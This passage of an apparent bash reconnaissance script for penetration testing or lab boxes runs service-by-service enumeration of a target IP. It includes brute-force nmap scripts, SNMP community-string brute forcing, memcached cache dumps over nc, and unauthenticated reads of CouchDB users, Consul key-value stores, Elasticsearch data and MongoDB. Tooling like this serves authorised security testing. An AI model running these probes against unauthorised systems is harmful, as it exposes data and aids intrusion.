    info "Nmap POP3S scripts (TLS cert + capabilities)..."
    cmd "nmap -p 995 --script ssl-cert,ssl-enum-ciphers,pop3-capabilities -sV $IP -oA ./nmap/pop3s-scripts"
    nmap -p 995 --script ssl-cert,ssl-enum-ciphers,pop3-capabilities -sV "$IP" -oA ./nmap/pop3s-scripts
    log "POP3S → ./nmap/pop3s-scripts.*"
fi

# ─── IMAPS (993) ─────────────────────────────────────────────────────────────
if has_port 993; then
    section "IMAPS — Port 993"
    pdir 993
    info "Nmap IMAPS scripts (TLS cert + capabilities)..."
    cmd "nmap -p 993 --script ssl-cert,ssl-enum-ciphers,imap-capabilities -sV $IP -oA ./nmap/imaps-scripts"
    nmap -p 993 --script ssl-cert,ssl-enum-ciphers,imap-capabilities -sV "$IP" -oA ./nmap/imaps-scripts
    log "IMAPS → ./nmap/imaps-scripts.*"
fi

# ─── Oracle (1521) ───────────────────────────────────────────────────────────
if has_port 1521; then
    section "ORACLE — Port 1521"
    pdir 1521
    info "Nmap Oracle scripts (SID brute)..."
    cmd "nmap -p 1521 --script oracle-sid-brute -sV $IP -oA ./nmap/oracle-scripts"
    nmap -p 1521 --script oracle-sid-brute -sV "$IP" -oA ./nmap/oracle-scripts
    log "Oracle → ./nmap/oracle-scripts.*"
fi

# ─── VNC (5900 / 5901) ───────────────────────────────────────────────────────
if has_port 5900 || has_port 5901; then
    section "VNC — Ports 5900/5901"
    for VNC_PORT in 5900 5901; do
        if has_port "$VNC_PORT"; then
            pdir "$VNC_PORT"
            info "Nmap VNC scripts on port $VNC_PORT..."
            cmd "nmap -p $VNC_PORT --script vnc-info,vnc-title -sV $IP -oA ./nmap/vnc-${VNC_PORT}-scripts"
            nmap -p "$VNC_PORT" --script vnc-info,vnc-title -sV "$IP" -oA "./nmap/vnc-${VNC_PORT}-scripts"
            log "VNC $VNC_PORT → ./nmap/vnc-${VNC_PORT}-scripts.*"
        fi
    done
fi

# ─── Memcached (11211) ───────────────────────────────────────────────────────
if has_port 11211; then
    section "MEMCACHED — Port 11211"
    pdir 11211
    mkdir -p ./memcached
    info "Nmap Memcached scripts..."
    cmd "nmap -p 11211 --script memcached-info -sV $IP -oA ./nmap/memcached-scripts"
    nmap -p 11211 --script memcached-info -sV "$IP" -oA ./nmap/memcached-scripts
    info "Memcached stats/cachedump..."
    cmd "printf 'stats\\nstats slabs\\nstats cachedump 1 100\\n' | nc $IP 11211  (→ ./memcached/stats.txt)"
    { echo "stats"; echo "stats slabs"; echo "stats cachedump 1 100"; } \
        | nc "$IP" 11211 2>/dev/null | tee ./memcached/stats.txt || true
    log "Memcached → ./memcached/stats.txt"
fi

# ─── Elasticsearch (9200) ────────────────────────────────────────────────────
if has_port 9200; then
    section "ELASTICSEARCH — Port 9200"
    pdir 9200
    mkdir -p ./elasticsearch
    local SCHEME K_FLAG BASE
    SCHEME=$(svc_scheme 9200); K_FLAG=""; [[ "$SCHEME" == https ]] && K_FLAG="-k"
    BASE="${SCHEME}://$IP:9200"
    [[ "$SCHEME" == https ]] && info "Elasticsearch speaks TLS → using $BASE"
    info "Elasticsearch enumeration..."
    fetch ./elasticsearch/index.txt       "$BASE/"               -s
    fetch ./elasticsearch/indices.txt     "$BASE/_cat/indices"   -s
    fetch ./elasticsearch/sample-data.txt "$BASE/_search?size=100" -s
    log "Elasticsearch → ./elasticsearch/*"
fi

# ─── CouchDB (5984) ──────────────────────────────────────────────────────────
if has_port 5984; then
    section "COUCHDB — Port 5984"
    pdir 5984
    mkdir -p ./couchdb
    local SCHEME K_FLAG BASE
    SCHEME=$(svc_scheme 5984); K_FLAG=""; [[ "$SCHEME" == https ]] && K_FLAG="-k"
    BASE="${SCHEME}://$IP:5984"
    [[ "$SCHEME" == https ]] && info "CouchDB speaks TLS → using $BASE"
    info "CouchDB enumeration..."
    fetch ./couchdb/info.txt      "$BASE/"               -s
    fetch ./couchdb/databases.txt "$BASE/_all_dbs"       -s
    fetch ./couchdb/users.txt     "$BASE/_users/_all_docs" -s
    log "CouchDB → ./couchdb/*"
fi

# ─── Consul (8500) ───────────────────────────────────────────────────────────
if has_port 8500; then
    section "CONSUL — Port 8500"
    pdir 8500
    mkdir -p ./consul
    local SCHEME K_FLAG BASE
    SCHEME=$(svc_scheme 8500); K_FLAG=""; [[ "$SCHEME" == https ]] && K_FLAG="-k"
    BASE="${SCHEME}://$IP:8500"
    [[ "$SCHEME" == https ]] && info "Consul speaks TLS → using $BASE"
    info "Consul enumeration..."
    fetch ./consul/services.txt "$BASE/v1/catalog/services" -s
    fetch ./consul/kv-store.txt "$BASE/v1/kv/?recurse"      -s
    log "Consul → ./consul/*"
fi

# ─── Java Debug (5005) ───────────────────────────────────────────────────────
if has_port 5005; then
    section "JAVA DEBUG — Port 5005"
    pdir 5005
    finding "JAVA DEBUG (jdwp) PORT 5005 OPEN — potential RCE vector (jdwp-shellifier); verify by hand"
    echo "Java Debug Wire Protocol on 5005 — potential RCE vector" | tee ./nmap/java-debug-alert.txt
fi

# ─── Solr (8983) ─────────────────────────────────────────────────────────────
if has_port 8983; then
    section "SOLR — Port 8983"
    pdir 8983
    mkdir -p ./solr
    local SCHEME K_FLAG BASE
    SCHEME=$(svc_scheme 8983); K_FLAG=""; [[ "$SCHEME" == https ]] && K_FLAG="-k"
    BASE="${SCHEME}://$IP:8983"
    [[ "$SCHEME" == https ]] && info "Solr speaks TLS → using $BASE"
    info "Solr enumeration..."
    fetch ./solr/index.txt "$BASE/solr/"            -s
    fetch ./solr/cores.txt "$BASE/solr/admin/cores" -s
    log "Solr → ./solr/*"
fi

# ─── Kibana (5601) ───────────────────────────────────────────────────────────
if has_port 5601; then
    section "KIBANA — Port 5601"
    pdir 5601
    mkdir -p ./kibana
    local SCHEME K_FLAG BASE
    SCHEME=$(svc_scheme 5601); K_FLAG=""; [[ "$SCHEME" == https ]] && K_FLAG="-k"
    BASE="${SCHEME}://$IP:5601"
    [[ "$SCHEME" == https ]] && info "Kibana speaks TLS → using $BASE"
    info "Kibana enumeration..."
    fetch ./kibana/saved-objects.txt "$BASE/api/saved_objects" -s
    cmd "curl $K_FLAG -s $BASE/app/kibana | head -50"
    { printf '# URL: %s\n# ---\n' "$BASE/app/kibana"
      curl $K_FLAG -s "$BASE/app/kibana" 2>/dev/null | head -50; } | tee ./kibana/app.txt
    log "Kibana → ./kibana/*"
fi

# ─── Cassandra (9042) ────────────────────────────────────────────────────────
if has_port 9042; then
    section "CASSANDRA — Port 9042"
    pdir 9042
    info "Nmap Cassandra scripts..."
    cmd "nmap -p 9042 --script cassandra-brute -sV $IP -oA ./nmap/cassandra-scripts"
    nmap -p 9042 --script cassandra-brute -sV "$IP" -oA ./nmap/cassandra-scripts
    log "Cassandra → ./nmap/cassandra-scripts.*"
fi

# ─── Kafka (9092) ────────────────────────────────────────────────────────────
if has_port 9092; then
    section "KAFKA — Port 9092"
    pdir 9092
    mkdir -p ./kafka
    warn "Kafka broker on 9092 — check for broker enumeration tools (kafkacat)."
    echo "Kafka broker detected on port 9092" | tee ./kafka/detected.txt
fi

# ─── MongoDB (27017) ─────────────────────────────────────────────────────────
# Unauthenticated READ enumeration only (like the Redis/Elasticsearch/CouchDB blocks).
if has_port 27017; then
    section "MONGODB — Port 27017"
    pdir 27017
    mkdir -p ./mongodb
    info "Nmap MongoDB scripts..."
    cmd "nmap -p 27017 --script mongodb-info,mongodb-databases -sV $IP -oA ./nmap/mongodb-scripts"
    nmap -p 27017 --script mongodb-info,mongodb-databases -sV "$IP" -oA ./nmap/mongodb-scripts
    log "Nmap MongoDB → ./nmap/mongodb-scripts.*"

    if command -v mongosh &>/dev/null; then
        info "mongosh — unauthenticated database list..."
        cmd "mongosh --host $IP --quiet --eval 'JSON.stringify(db.adminCommand({listDatabases:1}))'"
        mongosh --host "$IP" --quiet --eval "JSON.stringify(db.adminCommand({listDatabases:1}))" \
            2>/dev/null | tee ./mongodb/databases.txt || true
    elif command -v mongo &>/dev/null; then
        info "mongo — unauthenticated database list..."
        cmd "mongo --host $IP --quiet --eval 'printjson(db.adminCommand({listDatabases:1}))'"
        mongo --host "$IP" --quiet --eval "printjson(db.adminCommand({listDatabases:1}))" \
            2>/dev/null | tee ./mongodb/databases.txt || true
    else
        warn "No mongosh/mongo client — nmap scripts only. Manual: mongosh --host $IP"
    fi
    log "MongoDB → ./mongodb/*"
    grep -qi '"databases"' ./mongodb/databases.txt 2>/dev/null \
        && finding "MongoDB allows unauthenticated access (port 27017) → ./27017/mongodb/databases.txt"
fi

# ─── HTTP / HTTPS (run last) ─────────────────────────────────────────────────
# Deliberately placed at the end of enumerate_services: enum_http is by far the
# heaviest service block (whatweb, header/file sweeps, backup-file bruteforce,
# phpinfo parsing, plus backgrounded nmap http-enum/gobuster/feroxbuster/nikto/
# wpscan/etc.) and was previously right after DNS, so a box with a slow web app
# starved every other foreground service block (SMB, Kerberos, LDAP, RDP, AD-DC,
# databases, ...) behind it. Running it last means the fast, cheap service checks
# (88, 135, 139, 389, 445, 3389, ...) always get scanned before the webserver work.
#
# Common HTTP/HTTPS ports. The full-scan re-run (Phase 4b) feeds new ports through
# here too, so a web app on any of these found only by -p- still gets deep enum.
# web_scheme flips the default when nmap -sV detected TLS on the port (and vice versa).
for PORT in 80 8080 8000 8888 8008 8081 8082 8180 8090 3000 5000 9000 9090 7001; do
    has_port "$PORT" && enum_http "$PORT" "$(web_scheme "$PORT" http)"
done

for PORT in 443 8443 9443 4443 8834; do
    has_port "$PORT" && enum_http "$PORT" "$(web_scheme "$PORT" https)"
done

cd "$IPDIR"   # restore recon/<IP> root for the caller (Phase 4 reads ./nmap/full.gnmap)
}   # ── end enumerate_services ──────────────────────────────────────────────

# ── Phase 3: Service Enumeration (quick-scan ports) ──────────────────────────
section "Phase 3 — Service Enumeration (quick top-1000 ports)"
enumerate_services

# ── Phase 4: Wait for Full TCP Scan ──────────────────────────────────────────
section "Phase 4 — Full TCP Scan Results"
if [[ -n "$FULL_TCP_PID" ]]; then
    info "Waiting for full TCP scan to finish [PID: $FULL_TCP_PID]... (Ctrl+C to skip)"
    CUR_WAIT_PID="$FULL_TCP_PID"; wait "$FULL_TCP_PID" 2>/dev/null || true; CUR_WAIT_PID=""
    log "Full TCP scan complete → ./nmap/full.*"
else
    log "Using cached full TCP scan → ./nmap/full.*"
fi

ALL_PORTS=$(grep "open" ./nmap/full.gnmap 2>/dev/null \
    | grep -oP '\d+/open' | cut -d/ -f1 | sort -un | paste -sd, || true)

if [[ -n "$ALL_PORTS" ]]; then
    log "All open ports (full scan): $ALL_PORTS"

    # Find ports in full scan but not in quick scan
    # Note: comm requires lexicographically sorted input — use plain sort (not -n)
    NEW_PORTS=$(comm -23 \
        <(echo "$ALL_PORTS" | tr ',' '\n' | sort) \
        <(echo "${OPEN_PORTS:-}" | tr ',' '\n' | sort) \
        | paste -sd, || true)

    if [[ -n "$NEW_PORTS" ]]; then
        warn "New ports found (not in quick scan): $NEW_PORTS"
        info "Running targeted script scan on new ports..."
        cmd "nmap -sC -sV -p $NEW_PORTS $IP -oA ./nmap/targeted-new"
        nmap -sC -sV -p "$NEW_PORTS" "$IP" -oA ./nmap/targeted-new
        log "Targeted new → ./nmap/targeted-new.*"

        # Deep per-service enumeration for the full-scan-only ports (not just a
        # banner). Narrow OPEN_PORTS to the new ports so has_port fires only their
        # blocks, then restore the full set for the catch-all below.
        section "Phase 4b — Deep Service Enumeration (full-scan-only ports)"
        OPEN_PORTS="$NEW_PORTS"
        enumerate_services
        OPEN_PORTS="$ALL_PORTS"
    else
        log "No additional ports beyond quick scan."
    fi

    info "Running final targeted scan on all open ports..."
    cmd "nmap -sC -sV -p $ALL_PORTS $IP -oA ./nmap/targeted-all"
    nmap -sC -sV -p "$ALL_PORTS" "$IP" -oA ./nmap/targeted-all
    log "Targeted all → ./nmap/targeted-all.*"

    # searchsploit (item 1) — offline lookup on the complete version set.
    run_searchsploit ./nmap/targeted-all.xml ./exploits/targeted-all.txt
    [[ -s ./exploits/targeted-all.txt ]] && finding "searchsploit (all ports) matches → ./exploits/targeted-all.txt"

    # ── Catch-All: Banner scan for any port not explicitly handled ────────────
    # (plain assignment, not `local` — this runs at script top level, not in a function)
    # Keep this list in sync with the HTTP/HTTPS port loops and the summary dir list:
    # a port enumerated above but missing here gets needlessly re-scanned as "unknown".
    KNOWN="21 22 23 25 43 53 79 80 88 110 111 135 139 143 161 389 443 445 \
           587 636 873 993 995 1433 1521 2049 3000 3306 3389 4443 5000 5005 5432 5601 5900 5901 \
           5984 5985 5986 6379 7001 8000 8008 8080 8081 8082 8090 8180 8443 8500 8834 8888 8983 \
           9000 9042 9090 9092 9200 9443 11211 27017"
    UNKNOWN_FOUND=false
    for PORT in $(echo "$ALL_PORTS" | tr ',' '\n'); do
        if ! echo "$KNOWN" | tr ' ' '\n' | grep -qx "$PORT"; then
            $UNKNOWN_FOUND || section "Catch-All — Unrecognized Ports"
            UNKNOWN_FOUND=true
            warn "Unrecognized port $PORT — running generic banner scan..."
            cmd "nmap -p $PORT -sV -sC --script banner $IP -oA ./nmap/unknown-${PORT}"
            nmap -p "$PORT" -sV -sC --script banner "$IP" \
                -oA "./nmap/unknown-${PORT}" 2>/dev/null
            log "Generic scan → ./nmap/unknown-${PORT}.*"
        fi
    done
fi

# ── Phase 5: UDP Results ──────────────────────────────────────────────────────
section "Phase 5 — UDP Scan Results"
if [[ -n "$UDP_PID" ]]; then
    info "Waiting for UDP scan to finish [PID: $UDP_PID]... (Ctrl+C to skip)"
    CUR_WAIT_PID="$UDP_PID"; wait "$UDP_PID" 2>/dev/null || true; CUR_WAIT_PID=""
    log "UDP scan complete → ./nmap/udp-top100.*"
else
    log "Using cached UDP scan → ./nmap/udp-top100.*"
fi

UDP_OPEN=$(grep "open" ./nmap/udp-top100.gnmap 2>/dev/null \
    | grep -oP '\d+/open' | cut -d/ -f1 | sort -un | paste -sd, || true)
[[ -n "$UDP_OPEN" ]] && log "Open UDP ports: $UDP_OPEN" || log "No open UDP ports found."

# SNMP on UDP if not already handled via TCP
if echo "$UDP_OPEN" | tr ',' '\n' | grep -qx "161" && ! has_port 161; then
    section "SNMP (UDP/161) — Found in UDP Scan"
    pdir 161
    mkdir -p ./snmp
    info "onesixtyone — community string brute force..."
    if [[ -f "$SNMP_WL" ]]; then
        cmd "onesixtyone -c $SNMP_WL $IP"
        onesixtyone -c "$SNMP_WL" "$IP" 2>/dev/null | tee ./snmp/community-strings.txt || true
    fi

    info "SNMPwalk v1 + v2c..."
    # ".1" root: default walk is mib-2 only and skips enterprises MIBs — see the
    # TCP SNMP block above.
    for COMM in public private community manager; do
        cmd "snmpwalk -c $COMM -v1 $IP .1  (→ ./snmp/walk-v1-${COMM}.txt)"
        snmpwalk -c "$COMM" -v1 "$IP" .1 2>/dev/null \
            | tee "./snmp/walk-v1-${COMM}.txt" > /dev/null || true
    done
    cmd "snmpwalk -c public -v 2c $IP .1  (→ ./snmp/walk-v2c-public.txt)"
    snmpwalk -c public -v 2c "$IP" .1 2>/dev/null \
        | tee ./snmp/walk-v2c-public.txt > /dev/null || true
    log "SNMP → ./snmp/walk-*.txt"

    EXTEND_CMDS=$(grep -hE '8072\.1\.3\.2\.2\.1\.2\.' ./snmp/walk-v1-*.txt ./snmp/walk-v2c-public.txt 2>/dev/null \
        | sed -E 's/.*= STRING:[[:space:]]*//' | sort -u)
    if [[ -n "$EXTEND_CMDS" ]]; then
        finding "SNMP NET-SNMP-EXTEND-MIB scripts configured (port 161) → ./161/snmp/walk-*.txt"
        while IFS= read -r XC; do
            [[ -z "$XC" ]] && continue
            finding "  SNMP extend command: $XC"
        done <<< "$EXTEND_CMDS"
    fi
fi

# DNS on UDP if not already handled
if echo "$UDP_OPEN" | tr ',' '\n' | grep -qx "53" && ! has_port 53; then
    section "DNS (UDP/53) — Found in UDP Scan"
    # Absolute path: the UDP-SNMP block above may have pdir'd us into $IPDIR/161,
    # and this block has no pdir of its own — keep the host-wide scan in $IPDIR/nmap.
    cmd "nmap -sU -p 53 --script dns-nsid,dns-recursion -sV $IP -oA $IPDIR/nmap/dns-udp"
    nmap -sU -p 53 --script dns-nsid,dns-recursion -sV "$IP" -oA "$IPDIR/nmap/dns-udp"
    log "DNS UDP → ./nmap/dns-udp.*"
fi

# ── Phase 6: Wait for All Background Tools ───────────────────────────────────
section "Phase 6 — Waiting for Background Tools"

if [[ ${#BG_PIDS[@]} -gt 0 ]]; then
    for i in "${!BG_PIDS[@]}"; do
        local_pid="${BG_PIDS[$i]}"
        local_desc="${BG_DESCS[$i]}"
        if kill -0 "$local_pid" 2>/dev/null; then
            info "Waiting: $local_desc [PID: $local_pid]... (Ctrl+C to skip)"
            CUR_WAIT_PID="$local_pid"; wait "$local_pid" 2>/dev/null || true; CUR_WAIT_PID=""
            log "Done: $local_desc"
        else
            log "Already done: $local_desc"
        fi
    done
else
    log "No slow background tools were launched."
fi

# ── Post-process vhost results into FINDINGS ─────────────────────────────────
# Vhost scans run in the background, so their hits can only be collected now that
# Phase 6 has reaped them. ffuf CSV: line 1 is a header, any further rows are
# vhosts that survived the baseline filter. gobuster txt: "Found:" lines.
for csv in "$IPDIR"/*/vhosts/*.csv; do
    [[ -e "$csv" ]] || continue
    while IFS=, read -r fuzz _url _redir _pos status _rest; do
        fuzz="${fuzz//\"/}"; status="${status//\"/}"
        [[ -z "$fuzz" || "$fuzz" == "FUZZ" ]] && continue
        finding "VHOST candidate '${fuzz}' [HTTP ${status}] (${csv#"$IPDIR"/}) — add to /etc/hosts & re-enum"
    done < <(tail -n +2 "$csv" 2>/dev/null)
done
for gb in "$IPDIR"/*/vhosts/*gobuster*.txt; do
    [[ -e "$gb" ]] || continue
    while IFS= read -r line; do
        [[ -z "$line" ]] && continue
        finding "VHOST candidate (gobuster) ${line#Found: } (${gb#"$IPDIR"/}) — add to /etc/hosts & re-enum"
    done < <(grep -i "Found:" "$gb" 2>/dev/null)
done

# ── Summary ───────────────────────────────────────────────────────────────────
section "Enumeration Complete — Summary"
echo ""
echo -e "  ${BOLD}Target:${NC}       $IP${DOMAIN:+ ($DOMAIN)}"
echo -e "  ${BOLD}TCP (quick):${NC}  ${OPEN_PORTS:-none}"
echo -e "  ${BOLD}TCP (full):${NC}   ${ALL_PORTS:-none}"
echo -e "  ${BOLD}UDP:${NC}          ${UDP_OPEN:-none}"
echo ""
# Consolidated findings rollup (item 2). Per-port paths are relative to recon/<IP>/.
if [[ -s "$IPDIR/FINDINGS.txt" ]]; then
    echo ""
    echo -e "  ${BOLD}${RED}▶ FINDINGS (verify by hand) — $IPDIR/FINDINGS.txt:${NC}"
    sed 's/^/    /' "$IPDIR/FINDINGS.txt"
else
    echo ""
    echo -e "  ${BOLD}No findings were flagged. Still review raw output below.${NC}"
fi

echo ""
echo -e "  ${BOLD}Key output locations:${NC}"
echo "    ./enum.log       Full run transcript (this session)"
echo "    ./FINDINGS.txt   Consolidated flagged hits (verify by hand)"
echo "    ./exploits/      searchsploit matches (offline lookup, not run)"
echo "    ./nmap/          All nmap scans (quick, full, targeted, per-service)"
echo "    ./gobuster/      Directory enumeration"
echo "    ./vhosts/        Vhost (Host-header) enumeration — ffuf/gobuster"
echo "    ./whois/         WHOIS/registry queries + harvested emails & hostnames"
echo "    ./ad/            AD DC enum (null-session LDAP users/groups, AS-REP hashes)"
echo "    ./feroxbuster/   Recursive directory brute force"
echo "    ./nikto/         Web vulnerability scans"
echo "    ./whatweb/       Technology identification"
echo "    ./curl/          Headers, robots.txt, .git, .env, standard files"
echo "    ./smbclient/ ./smbmap/ ./nxc/ ./rpcclient/ ./enum4linux/  (SMB/RPC enum)"
echo "    ./snmp/          SNMP community strings + walks"
echo "    ./ldap/          LDAP anonymous enumeration"
echo "    ./kerberos/      Kerberos username enumeration (kerbrute userenum)"
echo "    ./nfs/           NFS exports + RPC services"
echo "    ./rsync/         Rsync module listing"
echo "    ./ftp/           FTP anonymous listing"
echo "    ./files/         Backup + config file discovery (web)"
echo "    ./admin-panels/  Discovered admin/login panels"
echo "    ./vulnerabilities/ Info disclosure + dangerous HTTP methods"
echo "    ./sqli-candidates/ ./template-injection/ ./xxe-candidates/ ./ssrf-candidates/  (web vuln leads)"
echo "    ./upload-endpoints/ ./credential-leakage/ ./directory-listing/  (web vuln leads)"
echo "    ./mysql/ ./mongodb/ ./memcached/ ./elasticsearch/ ./couchdb/ ./consul/ ./solr/ ./kibana/  (service data)"
echo "    (Redis output is under ./nmap/redis-*.txt)"
echo ""
echo -e "  ${BOLD}Next steps:${NC}"
echo "    • Start with ./FINDINGS.txt and ./exploits/, then review each open port"
echo "    • Check ./gobuster/ and ./feroxbuster/ for interesting paths"
echo "    • Check ./enum4linux/full-enum.txt and ./rpcclient/ for SMB users/shares"
echo "    • Check ./snmp/ for community strings and enumerated data"
[[ -n "$DOMAIN" ]] && echo "    • Check ./vhosts/ for virtual hosts (add hits to /etc/hosts, then re-enum)"
echo ""
# Prune empty files/folders now (clean message ordering); the EXIT trap no-ops after this.
prune_empty
echo -e "${GREEN}[+] Done.${NC}"
